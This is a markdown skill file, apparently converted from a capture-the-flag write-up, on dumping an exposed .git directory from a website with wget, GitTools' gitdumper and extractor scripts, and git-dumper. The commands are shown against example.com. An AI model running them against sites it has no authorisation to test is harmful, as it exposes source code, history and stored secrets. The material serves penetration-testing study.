---
id: challenge-dump-git-repository-from-website-789fee
name: dump git repository from website
description: We can simply use wget command in Linux to download the git repository. After that, we can investigate files or all histories.
category: pwn
triggers: [dump git repository from website, general, unknown, dump, git, repository, website]
tools: [wget, python, git]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-c23ac12c3a4a
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# dump git repository from website

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-c23ac12c3a4a.json` (`TECH-F166A6C1A9D31659`)
**Source validation:** `imported`

## When to use

- dump git repository from website
- general
- Unknown

## Steps

### 1. Dumping

We can simply use wget command in Linux to download the git repository. After that, we can investigate files or all histories.

```bash
# -r: Recursive
wget -r https://example.com/.git/
cd example.com
git log --stat
git checkout
```

### 2. Dumping with gitdumper and extracter

GitTools downloads Git repository of the web application. To dump the repository, execute the following commands. We should get the git repository in local. Then extract the entire project by executing the following. Now we retrieve the entire git project from website. It is stored in “./new_example” folder. We can investigate the repository.

```bash
wget https://raw.githubusercontent.com/internetwache/GitTools/master/Dumper/gitdumper.sh
chmod +x gitdumper.sh
./gitdumper.sh https://example.com/.git/ ./example
```

### 3. Dumping with gitdumper and extracter (command 2)

GitTools downloads Git repository of the web application. To dump the repository, execute the following commands. We should get the git repository in local. Then extract the entire project by executing the following. Now we retrieve the entire git project from website. It is stored in “./new_example” folder. We can investigate the repository.

```bash
wget https://raw.githubusercontent.com/internetwache/GitTools/master/Extractor/extractor.sh
chmod +x extractor.sh
./extractor.sh ./example ./new_example
```

### 4. Dumping with Git-Dumper

git-dumper is an useful Python package.

```bash
pip install git-dumper
git-dumper https://example.com/.git ./dumped
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
